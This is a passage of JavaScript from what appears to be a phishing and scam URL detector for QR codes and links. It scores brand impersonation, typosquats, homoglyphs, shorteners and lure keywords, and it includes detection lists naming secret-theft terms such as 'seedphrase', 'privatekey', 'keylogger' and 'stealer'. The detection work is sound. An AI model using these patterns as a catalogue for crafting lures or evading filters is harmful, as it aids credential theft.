  "stream", "team", "steak", "stead", "steal", "phase", "chose", "chaste",
  "case", "base", "chase", "purchase", "apply", "ample", "apple", "pineapple",
  "snapple", "appleinsider", "applebees", "giggle", "google", "amazon",
  "github", "gitpod", "gitlab", "gitops", "payday", "payload", "payment",
  "payroll", "paywall", "dropbox", "sandbox", "mapbox", "inbox", "outbox",
  "toolbox", "letterbox", "chatterbox", "face", "book", "notebook",
  "storybook", "cookbook", "handbook", "playbook", "lookbook", "yearbook",
  "chromebook", "macbook", "link", "linked", "flink", "blink", "slink",
  "cloud", "icloud", "soundcloud", "mixcloud", "nextcloud", "owncloud",
  "phantomjs", "ledgered", "chased", "chaser", "steamer", "steamed",
  "upstairs", "upside", "upscale", "upstream", "uptake", "uptown",
  "startup", "backup", "setup", "lookup", "cleanup", "popups", "checkup",
  "wisely", "wiseau", "wiseman", "zoominfo", "stripes", "striped", "adobes",
]);

const URL_SHORTENERS = new Set([
  "bit.ly", "tinyurl.com", "t.co", "goo.gl", "ow.ly", "is.gd", "buff.ly",
  "rb.gy", "cutt.ly", "rebrand.ly", "shorturl.at", "t.ly", "tiny.cc",
  "lnkd.in", "qr.me", "qrco.de", "l.ead.me", "s.id", "v.gd", "bl.ink",
  "shrtco.de", "rebrandly.com", "short.io", "dub.sh", "dub.co", "bit.do",
  "tiny.one", "goo.su", "clck.ru", "vk.cc", "u.to", "x.co", "t2m.io",
  "linktr.ee", "scan.me", "qr1.be", "qrfy.com", "me-qr.com", "flowcode.com",
  "uniqode.com", "hovercode.com", "short.cm", "switchy.io", "sniply.io",
  "dlvr.it", "ift.tt", "surl.li", "rotf.lol", "kutt.it", "shlink.io",
  "vurl.com", "mcaf.ee", "ouo.io", "adf.ly", "bc.vc", "zpr.io",
  "shorturl.asia", "qrcodes.pro", "qr-code.click", "q-r.to", "qr.ae",
  "qr.page", "qr.net", "shorte.st", "trib.al", "fb.me", "aka.ms", "g.co",
  "amzn.to", "amzn.eu", "spoti.fi",
]);

const DANGEROUS_DOWNLOAD_EXTS = [
  ".exe", ".msi", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".hta", ".apk",
  ".dmg", ".pkg", ".iso", ".lnk", ".jar", ".pif",
];

const CODE_HOST_DOMAINS = new Set([
  "github.com", "gitlab.com", "bitbucket.org", "codeberg.org", "gitea.com", "sr.ht",
]);

const EXPLICIT_PHISH_TERMS = [
  "phish", "phishing", "scam", "malware", "trojan", "ransomware", "exploit",
  "drainer", "seedphrase", "seed-phrase", "mnemonic", "privatekey",
  "private-key", "keylogger", "webscr", "fakelogin", "fake-login", "spoof",
  "stealer", "carding",
];

const LURE_KEYWORDS = [
  "login", "log-in", "signin", "sign-in", "verify", "verification", "account",
  "update", "secure", "security", "banking", "wallet", "airdrop", "claim",
  "suspend", "suspended", "password", "passwd", "kyc", "refund", "confirm",
  "unlock", "credential", "auth", "billing", "giveaway", "prize", "winner",
  "reward", "giftcard", "gift-card", "urgent", "locked", "unusual", "recover",
  "recovery", "redelivery", "customs", "parcel", "invoice", "payroll",
  "webmail", "cpanel", "sso", "2fa", "mfa", "otp", "reset", "validate",
  "reverify", "reactivate", "bonus", "tax-refund", "toll", "overdue",
  ...EXPLICIT_PHISH_TERMS,
];

const BRAND_LURE_ATTACHMENTS = [
  "login", "signin", "verify", "secure", "security", "support", "account",
  "auth", "update", "billing", "wallet", "confirm", "alert", "portal",
  "online", "service", "help", "pay", "bank", "card", "id", "mail", "cloud",
  "app", "recover", "unlock", "claim", "airdrop", "gift", "official", "check",
  "refund", "kyc", "reset",
];

function getRegistrableDomain(hostname) {
  const clean = hostname.toLowerCase().replace(/\.$/, "");
  const parts = clean.split(".");
  if (parts.length <= 2) return clean;
  const last2 = parts.slice(-2).join(".");
  return SECOND_LEVEL_TLDS.has(last2) && parts.length >= 3
    ? parts.slice(-3).join(".")
    : last2;
}

function isMultiTenantHost(hostname) {
  const h = hostname.toLowerCase().replace(/\.$/, "");
  if (MULTI_TENANT_HOSTS.has(h)) return true;
  for (const mt of MULTI_TENANT_HOSTS) {
    if (h.endsWith(`.${mt}`)) return true;
  }
  return false;
}

function hasTrustedSuffix(hostname) {
  const lower = hostname.toLowerCase();
  return TRUSTED_SUFFIXES.some((suf) => lower.endsWith(suf));
}

function isTrustedHost(hostname, allowlist = []) {
  const h = hostname.toLowerCase().replace(/\.$/, "");
  if (h === "localhost" || h === "127.0.0.1" || h === "[::1]") return true;
  const allowMatch = allowlist.some((d) => {
    const clean = d.trim().toLowerCase().replace(/^www\./, "");
    return clean.length > 0 && (h === clean || h.endsWith(`.${clean}`));
  });
  if (allowMatch) return true;
  if (isMultiTenantHost(h)) return false;
  const reg = getRegistrableDomain(h);
  return TRUSTED_DOMAINS.has(h) || TRUSTED_DOMAINS.has(reg) || hasTrustedSuffix(h);
}

function isSameBrandFamily(hostA, hostB) {
  const a = hostA.toLowerCase();
  const b = hostB.toLowerCase();
  if (a === b) return true;
  for (const entry of BRANDS) {
    const aMatch = entry.officialDomains.some((d) => a === d || a.endsWith(`.${d}`));
    const bMatch = entry.officialDomains.some((d) => b === d || b.endsWith(`.${d}`));
    if (aMatch && bMatch) return true;
  }
  return false;
}

function shannonEntropy(str) {
  if (!str) return 0;
  const counts = new Map();
  for (const ch of str) counts.set(ch, (counts.get(ch) || 0) + 1);
  let ent = 0;
  for (const cnt of counts.values()) {
    const p = cnt / str.length;
    ent -= p * Math.log2(p);
  }
  return ent;
}

function levenshtein(a, b) {
  const m = a.length;
  const n = b.length;
  const dp = Array.from({ length: m + 1 }, () => Array(n + 1).fill(0));
  for (let i = 0; i <= m; i++) dp[i][0] = i;
  for (let j = 0; j <= n; j++) dp[0][j] = j;
  for (let i = 1; i <= m; i++) {
    for (let j = 1; j <= n; j++) {
      const cost = a[i - 1] === b[j - 1] ? 0 : 1;
      dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + cost);
    }
  }
  return dp[m][n];
}

function normalizeHomoglyphs(str) {
  return str
    .toLowerCase()
    .replace(/0/g, "o")
    .replace(/1/g, "l")
    .replace(/3/g, "e")
    .replace(/4/g, "a")
    .replace(/5/g, "s")
    .replace(/7/g, "t")
    .replace(/rn/g, "m")
    .replace(/vv/g, "w");
}

function matchesOfficial(hostname, officialDomains) {
  const h = hostname.toLowerCase();
  return officialDomains.some((d) => h === d || h.endsWith(`.${d}`));
}

function detectBrandImpersonation(hostname, registrable, pathname, search, isTrusted) {
  if (isTrusted) return { kind: "none" };
  const hostLower = hostname.toLowerCase();
  const labels = hostLower.split(".");
  const regLabel = registrable.split(".")[0] || "";
  const normRegLabel = normalizeHomoglyphs(regLabel);
  const hostTokens = hostLower.split(/[.-]+/).filter(Boolean);
  const normHostTokens = hostTokens.map(normalizeHomoglyphs);
  const regParts = registrable.split(".").length;
  const subPart = labels.slice(0, Math.max(0, labels.length - regParts)).join(".");
  const subTokens = subPart.split(/[.-]+/).filter(Boolean);
  const normSubTokens = subTokens.map(normalizeHomoglyphs);
  const hasLureContext = LURE_KEYWORDS.some((kw) => `${hostLower}${pathname}${search}`.includes(kw));

  for (const entry of BRANDS) {
    if (matchesOfficial(hostLower, entry.officialDomains)) return { kind: "none" };
    const brand = entry.brand;
    const official = entry.officialDomains[0];

    if (
      subTokens.includes(brand) ||
      normSubTokens.includes(brand) ||
      subPart.includes(`${brand}.com`) ||
      subPart.includes(`${brand}-`) ||
      subPart.includes(`-${brand}`)
    ) {
      return { kind: "subdomain_spoof", brand, officialDomain: official };
    }

    const tokenHit = hostTokens.includes(brand) || normHostTokens.includes(brand);
    const affixHit =
      brand.length >= 4 &&
      (regLabel.startsWith(`${brand}-`) ||
        regLabel.endsWith(`-${brand}`) ||
        normRegLabel.startsWith(`${brand}-`) ||
        normRegLabel.endsWith(`-${brand}`) ||
        (normRegLabel === brand && regLabel !== brand));

    if (
      (tokenHit || affixHit) &&
      (entry.allowTypoMatch ||
        normRegLabel !== regLabel ||
        regLabel.includes("-") ||
        subPart.length > 0 ||
        hasLureContext ||
        HIGH_ABUSE_TLDS.has(labels[labels.length - 1] || "")) &&
      !SAFE_BRAND_WORDS.has(regLabel)
    ) {
      return { kind: "host_spoof", brand, officialDomain: official };
    }

    // Concatenated brand + lure words (e.g., paypalsecure, appleverify, googlelogin)
    if (
      brand.length >= 5 &&
      !SAFE_BRAND_WORDS.has(regLabel) &&
      (normRegLabel.includes(brand) || normalizeHomoglyphs(subPart).includes(brand))
    ) {
      const targetStr = normRegLabel.includes(brand) ? normRegLabel : normalizeHomoglyphs(subPart);
      if (BRAND_LURE_ATTACHMENTS.some((att) => targetStr.includes(`${brand}${att}`) || targetStr.includes(`${att}${brand}`))) {
        return { kind: "host_spoof", brand, officialDomain: official };
      }
    }

    // Edit-distance-1 typosquatting
    if (
      entry.allowTypoMatch &&
      brand.length >= 5 &&
      !SAFE_BRAND_WORDS.has(regLabel) &&
      Math.abs(normRegLabel.length - brand.length) <= 1
    ) {
      const d1 = levenshtein(regLabel, brand);
      const d2 = levenshtein(normRegLabel, brand);
      if (d1 === 1 || d2 === 1 || (normRegLabel === brand && regLabel !== brand)) {
        return { kind: "typosquat", brand, officialDomain: official };
      }
    }

    // Brand inside URL path alongside lure keywords or impersonated domain string
    const pathClean = pathname.toLowerCase();
    if (
      (pathClean.split("/").filter(Boolean).includes(brand) && hasLureContext) ||
      entry.officialDomains.some((dom) => pathClean.includes(dom))
    ) {
      return { kind: "phishing_path", brand, officialDomain: official };
    }
  }
  return { kind: "none" };
}

function sigmoid(z) {
  if (z > 20) return 1;
  if (z < -20) return 0;
  return 1 / (1 + Math.exp(-z));
}

function isIpv4(host) {
  return /^(?:\d{1,3}\.){3}\d{1,3}$/.test(host);
}

function isPrivateLanIp(host) {
  if (/^192\.168\.\d{1,3}\.\d{1,3}$/.test(host)) return true;
  if (/^10\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(host)) return true;
  const m = host.match(/^172\.(\d{1,3})\.\d{1,3}\.\d{1,3}$/);
  if (m) {
    const second = Number(m[1]);
    return second >= 16 && second <= 31;
  }
  return false;
}

function isEncodedOrIpv6Ip(host) {
  return host.startsWith("[") || /^0x[0-9a-f]+$/i.test(host) || /^\d{7,}$/.test(host);
}

function hasIdnHomograph(host) {
  return (
    /[^\x00-\x7F]/.test(host) ||
    host.split(".").some((label) => label.toLowerCase().startsWith("xn--"))
  );
}

function isCodeViewerPath(url, regDomain) {
  return CODE_HOST_DOMAINS.has(regDomain)
    ? /\/(?:blob|tree|commit|commits|pull|issues|src|-\/blob|-\/tree)\//i.test(url.pathname)
    : false;
}

function parseAnchorDomain(anchorText) {
  if (!anchorText) return null;
  const trimmed = anchorText.trim();
  if (!trimmed || trimmed.length > 140 || trimmed.includes(" ")) return null;
  const explicitUrl = /^https?:\/\//i.test(trimmed) || /^www\./i.test(trimmed);
  const norm = normalizeUrlInput(trimmed);
  if (!norm) return null;
  try {
    const u = new URL(norm);
    return { domain: getRegistrableDomain(u.hostname), explicitUrl };
  } catch {
    return null;
  }
}

function extractEmbeddedRedirectTarget(urlObj) {
  const keys = ["url", "redirect", "redirect_uri", "next", "return", "returnurl", "goto", "dest", "destination", "target", "to", "u", "continue", "r", "link"];
  for (const key of keys) {
    const val = urlObj.searchParams.get(key);
    if (val && /^https?:\/\//i.test(val.trim())) {
      return val.trim();
    }
  }
  return null;
}

function runMlClassifier(ctx, onlineModel) {
  const {
    url,
    rawUrl,
    registrable,
    isTrusted,
    isAllowlisted,
    isMultiTenant,
    isSameOriginNavigation,
    isShortener,
    hasCredentialMasking,
    hasAnchorMismatch,
    hasHomographIdn,
    hasRawPublicIp,
    hasPrivateLanIpRisk,
    hasExecutableDownload,
    brandResult,
    phishingKeywordCount,
    explicitPhishCount,
    hasInsecureHttp,
    hasNonStandardPort,
    hasEmbeddedRedirect,
    source,
  } = ctx;

  const hostname = url.hostname.toLowerCase();
  const labels = hostname.split(".");
  const tld = labels[labels.length - 1] || "";
  const regLabel = registrable.split(".")[0] || "";
  const subdomainDepth = Math.max(0, labels.length - registrable.split(".").length);
  const alphaOnly = regLabel.replace(/[^a-z]/g, "");
  const digitCount = (regLabel.match(/\d/g) || []).length;
  const digitRatio = regLabel.length > 0 ? digitCount / regLabel.length : 0;
  const vowelCount = (alphaOnly.match(/[aeiou]/g) || []).length;
  const vowelRatio = alphaOnly.length >= 5 ? vowelCount / alphaOnly.length : 0.35;
  const hyphenCount = (hostname.match(/-/g) || []).length;
  const entropy = shannonEntropy(regLabel);
  const pctEncodingCount = (rawUrl.match(/%[0-9a-f]{2}/gi) || []).length;

  const deltas = onlineModel?.featureDeltas || {};
  const domainPrior = onlineModel?.domainPriors?.[hostname] ?? onlineModel?.domainPriors?.[registrable] ?? 0;

  // Calibrated baseline (-2.05) + feature weights + online adaptive deltas
  let logit = -2.05;
  const signals = [];
  const addWeight = (feature, label, baseImpact) => {
    const delta = deltas[feature] || 0;
    const impact = baseImpact + delta;
    if (Math.abs(impact) < 0.05) return;
    logit += impact;
    signals.push({ feature, label, impact: Number(impact.toFixed(2)) });
  };

  if (isAllowlisted) {
    addWeight("user_allowlist", "Domain explicitly trusted by you", -4.4);
  } else if (isTrusted) {
    addWeight("reputation_prior", `Verified reputable domain (${registrable})`, -3.1);
  } else if (STANDARD_REPUTABLE_TLDS.has(tld) && phishingKeywordCount === 0 && !isMultiTenant) {
    addWeight("standard_tld_prior", `Standard reputable TLD (.${tld})`, -0.2);
  }

  if (!isTrusted && Math.abs(domainPrior) >= 0.08) {
    logit += domainPrior;
    signals.push({
      feature: "adaptive_domain_prior",
      label:
        domainPrior > 0
          ? `Looping model elevated risk prior for ${registrable}`
          : `Looping model observed clean baseline for ${registrable}`,
      impact: Number(domainPrior.toFixed(2)),
    });
  }

  if (isSameOriginNavigation && !hasCredentialMasking && !hasAnchorMismatch) {
    addWeight("same_origin_nav", "Internal navigation on current site", -1.4);
  }
  if (url.protocol === "https:" && phishingKeywordCount === 0 && brandResult.kind === "none") {
    addWeight("https_transport", "Encrypted HTTPS transport", -0.15);
  }

  if (hasCredentialMasking) addWeight("credential_masking", "Deceptive '@' authority masking", 6.2);
  if (hasAnchorMismatch) addWeight("anchor_mismatch", "Displayed link domain mismatches real target", 6.0);
  if (hasHomographIdn) addWeight("homograph_idn", "IDN / Punycode homograph domain", 5.8);

  if (brandResult.kind === "subdomain_spoof" || brandResult.kind === "host_spoof") {
    addWeight("brand_spoof", `Impersonates ${brandResult.brand?.toUpperCase()} outside official domain`, 5.8);
  } else if (brandResult.kind === "typosquat") {
    addWeight("brand_typosquat", `Lookalike typosquat of ${brandResult.brand?.toUpperCase()}`, 5.2);
  } else if (brandResult.kind === "phishing_path") {
    addWeight("brand_phishing_path", `Untrusted host embeds ${brandResult.brand?.toUpperCase()} credential path`, 4.2);
  }

  if (hasRawPublicIp) addWeight("raw_public_ip", "Direct public IP address host", 4.3);
  if (hasPrivateLanIpRisk) addWeight("local_ip_phish", "Private LAN IP destination in QR/link", 3.6);
  if (hasExecutableDownload) addWeight("executable_download", "Direct executable/installer binary download", 4.6);

  if (isMultiTenant && !isTrusted) {
    const mtBase = phishingKeywordCount > 0 || brandResult.kind !== "none" ? 1.85 : source === "qr" ? 0.95 : 0.45;
    addWeight("multi_tenant_host", `User-controlled hosting platform (${registrable})`, mtBase);
  }

  const highAbuseTld = HIGH_ABUSE_TLDS.has(tld) && !isTrusted;
  const elevatedTld = ELEVATED_RISK_TLDS.has(tld) && !isTrusted;
  if (isShortener) addWeight("url_shortener", "Shortened redirect masks final target", 2.6);
  if (highAbuseTld) {
    addWeight("high_abuse_tld", `High-abuse TLD statistical prior (.${tld})`, 1.75);
  } else if (elevatedTld) {
    addWeight("elevated_tld", `Elevated-risk TLD prior (.${tld})`, 0.95);
  }

  if (!isTrusted && explicitPhishCount > 0) {
    addWeight("explicit_phish_term", "Explicit phishing/scam/drainer indicator in URL", 4.2);
  }

  if (!isTrusted && !isSameOriginNavigation && phishingKeywordCount > 0) {
    const kwImpact = phishingKeywordCount >= 3 ? 3.2 : phishingKeywordCount === 2 ? 2.25 : 1.35;
    addWeight("phishing_keywords", `Credential/urgency lure terms (${phishingKeywordCount})`, kwImpact);
    if (highAbuseTld || elevatedTld) {
      addWeight("tld_keyword_interaction", "Risky TLD combined with credential lure terms", 1.75);
    }
  }

  if (!isTrusted && regLabel.length >= 10 && entropy >= 3.55 && (digitRatio >= 0.2 || hyphenCount >= 2)) {
    addWeight("high_entropy_dga", `High lexical entropy (${entropy.toFixed(2)} bits) typical of burner domains`, 1.8);
  }
  if (!isTrusted && hyphenCount >= 3) {
    addWeight("excessive_hyphens", `Stacked hyphens in host (${hyphenCount})`, 1.45);
  }
  if (!isTrusted && regLabel.length >= 6 && digitRatio >= 0.35) {
    addWeight("high_digit_ratio", "Unusually high numeric density in domain name", 1.2);
  }
  if (!isTrusted && alphaOnly.length >= 7 && vowelRatio < 0.12) {
    addWeight("low_vowel_dga", "Pronounceability anomaly (possible DGA host)", 1.3);
  }
  if (!isTrusted && subdomainDepth >= 3) {
    addWeight("deep_subdomains", `Deep subdomain nesting (${subdomainDepth} levels)`, 1.35);
  }
  if (hasInsecureHttp) {
    const httpWeight = phishingKeywordCount > 0 ? 2.4 : source === "qr" ? 1.55 : 1.05;
    addWeight(
      "insecure_http",
      phishingKeywordCount > 0 ? "Unencrypted HTTP on credential/lure path" : "Unencrypted HTTP transport",
      httpWeight
    );
  }
  if (hasNonStandardPort && !isTrusted) {
    addWeight("non_standard_port", `Non-standard network port (:${url.port})`, 1.45);
  }
  if (hasEmbeddedRedirect && !isTrusted) {
    addWeight("open_redirect_param", "External redirect parameter on unverified host", 1.55);
  }
  if (!isTrusted && !isSameOriginNavigation && rawUrl.length > 240 && pctEncodingCount >= 8) {
    addWeight("obfuscated_encoding", "Heavily percent-encoded long URL", 1.15);
  }
  if (source === "qr" && !isTrusted && !isSameOriginNavigation && signals.some((s) => s.impact > 0)) {
    addWeight("qr_hidden_target", "Hidden QR destination carries unverified risk signals", 0.55);
  }

  const prob = sigmoid(logit);
  const scamProbability = Math.max(1, Math.min(99, Math.round(prob * 100)));
  const confidence = Math.max(55, Math.min(99, Math.round(50 + Math.abs(prob - 0.5) * 98)));
  const topSignals = [...signals]
    .sort((a, b) => Math.abs(b.impact) - Math.abs(a.impact))
    .slice(0, 4);

  const featureSummary =
    scamProbability < 25
      ? isTrusted
        ? `Verified reputable domain (${registrable}) · ${scamProbability}% ML risk`
        : `Clean lexical & structural profile · ${scamProbability}% ML risk`
      : scamProbability < 60
      ? `Moderate risk signals (${scamProbability}% ML scam probability)`
      : `High-confidence scam indicators (${scamProbability}% ML scam probability)`;

  return {
    modelVersion: MODEL_VERSION,
    scamProbability,
    confidence,
    trustedDomainMatch: isTrusted,
    sameOriginNavigation: isSameOriginNavigation,
    featureSummary,
    topSignals,
    activeFeatures: signals.filter((s) => s.impact > 0).map((s) => s.feature),
  };
}

function evaluateUrl(targetUrl, anchorText, sourcePageUrl, allowlistDomains, reasons, source, onlineModel, depth = 0) {
  let parsed;
  try {
    parsed = new URL(targetUrl);
  } catch {
    reasons.push({
      code: "MALFORMED_URL",
      severity: "high",
      title: "Malformed URL structure",
      detail: "This destination uses a broken or obfuscated URL syntax.",
      penalty: 48,
    });
    return { hostname: targetUrl, isShortener: false, isTrusted: false };
  }

  const hostname = parsed.hostname.toLowerCase();
  const registrable = getRegistrableDomain(hostname);
  const tld = hostname.split(".").pop() || "";
  const pathname = parsed.pathname.toLowerCase();
  const search = parsed.search.toLowerCase();
  const fullLower = targetUrl.toLowerCase();

  const isShortener = URL_SHORTENERS.has(hostname) || URL_SHORTENERS.has(registrable);
  const isMultiTenant = isMultiTenantHost(hostname);
  const isAllowlisted = allowlistDomains.some((d) => {
    const c = d.trim().toLowerCase().replace(/^www\./, "");
    return c.length > 0 && (hostname === c || hostname.endsWith(`.${c}`));
  });
  const trusted = isTrustedHost(hostname, allowlistDomains);

  let sameOrigin = false;
  if (sourcePageUrl) {
    try {
      const pageHost = new URL(sourcePageUrl).hostname.toLowerCase();
      sameOrigin =
        (!isMultiTenant && getRegistrableDomain(pageHost) === registrable) ||
        pageHost === hostname ||
        isSameBrandFamily(pageHost, hostname);
    } catch {
      sameOrigin = false;
    }
  }

  const hasCredentialMasking = !!(parsed.username || parsed.password || /https?:\/\/[^/]*@/.test(targetUrl));
  if (hasCredentialMasking) {
    reasons.push({
      code: "CREDENTIAL_MASKING",
      severity: "critical",
      title: "Deceptive '@' URL masking detected",
      detail: `Browsers ignore everything before '@', redirecting you to ${hostname}.`,
      penalty: 68,
    });
  }

  const anchorDomain = parseAnchorDomain(anchorText);
  const hasAnchorMismatch = !!(
    anchorDomain &&
    anchorDomain.domain !== registrable &&
    !isShortener &&
    !isSameBrandFamily(anchorDomain.domain, registrable) &&
    (!trusted || anchorDomain.explicitUrl)
  );
  if (hasAnchorMismatch && anchorDomain) {
    reasons.push({
      code: "ANCHOR_MISMATCH",
      severity: "critical",
      title: "Visible link text mismatches real destination",
      detail: `Link appears to say "${anchorDomain.domain}" but actually opens "${registrable}".`,
      penalty: 70,
    });
  }

  const hasHomograph = hasIdnHomograph(hostname);
  if (hasHomograph) {
    reasons.push({
      code: "HOMOGRAPH_IDN",
      severity: "critical",
      title: "Lookalike internationalized domain (IDN/Punycode)",
      detail: `Host "${hostname}" uses punycode or non-ASCII characters commonly abused to mimic trusted brands.`,
      penalty: 68,
    });
  }

  const isLoopback = hostname === "localhost" || hostname === "127.0.0.1" || hostname === "[::1]";
  const isPrivateIp = isPrivateLanIp(hostname);
  const hasRawPublicIp = (isIpv4(hostname) || isEncodedOrIpv6Ip(hostname)) && !isLoopback && !isPrivateIp;
  if (hasRawPublicIp) {
    reasons.push({
      code: "RAW_IP_HOST",
      severity: "high",
      title: "Direct IP address instead of domain name",
      detail: `Connecting directly to IP ${hostname} bypasses domain reputation and is common in phishing/malware.`,
      penalty: 50,
    });
  }

  let decodedPath = pathname;
  try {
    decodedPath = decodeURIComponent(pathname).toLowerCase();
  } catch {
    decodedPath = pathname;
  }
  const downloadExt = isCodeViewerPath(parsed, registrable)
    ? undefined
    : DANGEROUS_DOWNLOAD_EXTS.find((ext) => pathname.endsWith(ext) || decodedPath.endsWith(ext));
  const hasExecutableDownload = !!downloadExt;
  if (downloadExt) {
    reasons.push({
      code: "DANGEROUS_DOWNLOAD",
      severity: "critical",
      title: `Direct executable/installer download (${downloadExt})`,
      detail: `Opening this link initiates a download of a ${downloadExt} file, which can execute code on your device.`,
      penalty: 60,
    });
  }

  const brandResult = detectBrandImpersonation(hostname, registrable, pathname, search, trusted);
  if (brandResult.kind === "subdomain_spoof" || brandResult.kind === "host_spoof" || brandResult.kind === "typosquat") {
    reasons.push({
      code: "BRAND_IMPERSONATION",
      severity: "critical",
      title: `Possible ${brandResult.brand?.toUpperCase()} brand impersonation`,
      detail: `"${hostname}" resembles or embeds "${brandResult.brand}" outside official ${brandResult.officialDomain} domains.`,
      penalty: 65,
    });
  } else if (brandResult.kind === "phishing_path") {
    reasons.push({
      code: "BRAND_PHISHING_PATH",
      severity: "high",
      title: `Suspicious ${brandResult.brand?.toUpperCase()} credential path`,
      detail: `Unverified domain "${registrable}" references "${brandResult.brand}" in a sensitive path.`,
      penalty: 48,
    });
  }

  if (isShortener) {
    reasons.push({
      code: "URL_SHORTENER",
      severity: "medium",
      title: "Shortened link hides real destination",
      detail: `${registrable} masks where this link leads. Verify the expanded target before opening.`,
      penalty: 26,
    });
  }

  const combinedInspect = `${hostname}${pathname}${search}`;
  const explicitPhishHits = !trusted ? EXPLICIT_PHISH_TERMS.filter((kw) => combinedInspect.includes(kw)) : [];
  const matchedKeywords = !trusted && !sameOrigin ? LURE_KEYWORDS.filter((kw) => combinedInspect.includes(kw)) : [];

  if (explicitPhishHits.length > 0) {
    reasons.push({
      code: "PHISHING_TERM_DETECTED",
      severity: "critical",
      title: "Explicit phishing / scam indicator in URL",
      detail: `URL contains high-risk threat terminology (${explicitPhishHits.slice(0, 3).join(", ")}).`,
      penalty: 58,
    });
  }

  const hasPrivateLanIpRisk = isPrivateIp && (source === "qr" || matchedKeywords.length > 0 || parsed.protocol === "http:");
  if (hasPrivateLanIpRisk) {
    reasons.push({
      code: "LOCAL_IP_PHISHING",
      severity: matchedKeywords.length > 0 ? "critical" : "high",
      title: "Private local network IP address in QR/link",
      detail: `Points to internal IP ${hostname}, which is frequently used in evil-twin / local phishing attacks.`,
      penalty: matchedKeywords.length > 0 ? 58 : 38,
    });
  }

  const hasInsecureHttp = parsed.protocol === "http:" && !isLoopback;
  const hasNonStandardPort = !!(parsed.port && parsed.port !== "80" && parsed.port !== "443" && !isLoopback);
  const embeddedRedirect = extractEmbeddedRedirectTarget(parsed);
  const hasEmbeddedRedirect = !!embeddedRedirect;

  if (isMultiTenant && !trusted && (matchedKeywords.length > 0 || brandResult.kind !== "none" || source === "qr")) {
    reasons.push({
      code: "MULTI_TENANT_HOSTING",
      severity: matchedKeywords.length > 0 || brandResult.kind !== "none" ? "high" : "medium",
      title: `Hosted on shared platform (${registrable})`,
      detail: `Anyone can publish pages on ${registrable}; attackers frequently abuse it to host phishing QRs.`,
      penalty: matchedKeywords.length > 0 ? 30 : 28,
    });
  }

  if (HIGH_ABUSE_TLDS.has(tld) && !trusted) {
    reasons.push({
      code: "HIGH_ABUSE_TLD",
      severity: "medium",
      title: `High-risk top-level domain (.${tld})`,
      detail: `Domains ending in .${tld} are disproportionately abused in phishing and scam QR campaigns.`,
      penalty: 24,
    });
  } else if (ELEVATED_RISK_TLDS.has(tld) && !trusted && (source === "qr" || matchedKeywords.length > 0)) {
    reasons.push({
      code: "ELEVATED_RISK_TLD",
      severity: "medium",
      title: `Elevated-risk top-level domain (.${tld})`,
      detail: `Unverified .${tld} domain requires verification before trusting.`,
      penalty: 16,
    });
  }

  if (matchedKeywords.length >= 2 && !trusted) {
    reasons.push({
      code: "PHISHING_KEYWORDS",
      severity: matchedKeywords.length >= 3 ? "critical" : "high",
      title: "Multiple credential/urgency lure terms on unverified host",
      detail: `Destination combines sensitive lure terms (${matchedKeywords.slice(0, 4).join(", ")}).`,
      penalty: matchedKeywords.length >= 3 ? 45 : 30,
    });
  } else if (matchedKeywords.length === 1 && !trusted && (source === "qr" || hasInsecureHttp || HIGH_ABUSE_TLDS.has(tld) || isMultiTenant)) {
    reasons.push({
      code: "PHISHING_KEYWORD_QR",
      severity: "medium",
      title: `Sensitive lure keyword ("${matchedKeywords[0]}") on unverified domain`,
      detail: `Unverified destination requests "${matchedKeywords[0]}" interaction.`,
      penalty: 25,
    });
  }

  if (hasInsecureHttp) {
    const sensitive = matchedKeywords.length > 0 || LURE_KEYWORDS.some((kw) => fullLower.includes(kw));
    reasons.push({
      code: "INSECURE_HTTP",
      severity: sensitive ? "high" : source === "qr" ? "medium" : "low",
      title: sensitive ? "Unencrypted HTTP on sensitive/login page" : "Unencrypted HTTP connection",
      detail: sensitive
        ? "This link transmits sensitive or login traffic without HTTPS encryption."
        : "Connection does not use HTTPS encryption; traffic can be intercepted.",
      penalty: sensitive ? 36 : source === "qr" ? 26 : 14,
    });
  }

  if (hasNonStandardPort && !trusted) {
    reasons.push({
      code: "NON_STANDARD_PORT",
      severity: "medium",
      title: `Non-standard network port (:${parsed.port})`,
      detail: "Legitimate websites rarely serve public links over non-standard ports.",
      penalty: 24,
    });
  }

  if (embeddedRedirect && depth < 1) {
    const subReasons = [];
    evaluateUrl(embeddedRedirect, undefined, sourcePageUrl, allowlistDomains, subReasons, source, onlineModel, depth + 1);
    if (subReasons.length > 0) {
      for (const sr of subReasons) {
        if (!reasons.some((r) => r.code === sr.code)) {
          reasons.push({ ...sr, title: `Embedded redirect: ${sr.title}` });
        }
      }
    } else if (!trusted) {
      reasons.push({
        code: "OPEN_REDIRECT_PARAM",
        severity: "medium",
        title: "External redirect parameter in URL",
        detail: `Passes another destination (${embeddedRedirect.slice(0, 60)}) inside query parameters.`,
        penalty: 20,
      });
    }
  }

  const mlAssessment = runMlClassifier(
    {
      url: parsed,
      rawUrl: targetUrl,
      registrable,
      isTrusted: trusted,
      isAllowlisted,
      isMultiTenant,
      isSameOriginNavigation: sameOrigin,
      isShortener,
      hasCredentialMasking,
      hasAnchorMismatch,
      hasHomographIdn: hasHomograph,
      hasRawPublicIp,
      hasPrivateLanIpRisk,
      hasExecutableDownload,
      brandResult,
      phishingKeywordCount: matchedKeywords.length,
      explicitPhishCount: explicitPhishHits.length,
      hasInsecureHttp,
      hasNonStandardPort,
      hasEmbeddedRedirect,
      source,
    },
    onlineModel
  );

  if (reasons.length === 0 && mlAssessment.scamProbability >= 25) {
    const top = mlAssessment.topSignals.find((s) => s.impact > 0);
    if (top) {
      reasons.push({
        code: "ML_RISK_ELEVATED",
        severity: mlAssessment.scamProbability >= 60 ? "high" : "medium",
        title: `ML Classifier flagged suspicious URL pattern (${mlAssessment.scamProbability}% risk)`,
        detail: `${top.label}. Review destination carefully before opening.`,
        penalty: Math.min(48, Math.round(mlAssessment.scamProbability * 0.6)),
      });
    }
  }

  const isCleanTrusted = trusted && parsed.protocol === "https:" && reasons.length === 0;
  return { hostname, isShortener, isTrusted: isCleanTrusted, mlAssessment };
}

function hashId(source, raw) {
  let h = 2166136261;
  const key = `${source}:${raw}`;
  for (let i = 0; i < key.length; i++) {
    h ^= key.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return `ts_${source}_${(h >>> 0).toString(36)}`;
}

function analyzeScan(input, onlineModel = null) {
  const {
    source,
    rawContent,
    anchorText,
    resolvedUrl,
    redirectChain,
    sourcePageUrl,
    sourcePageTitle,
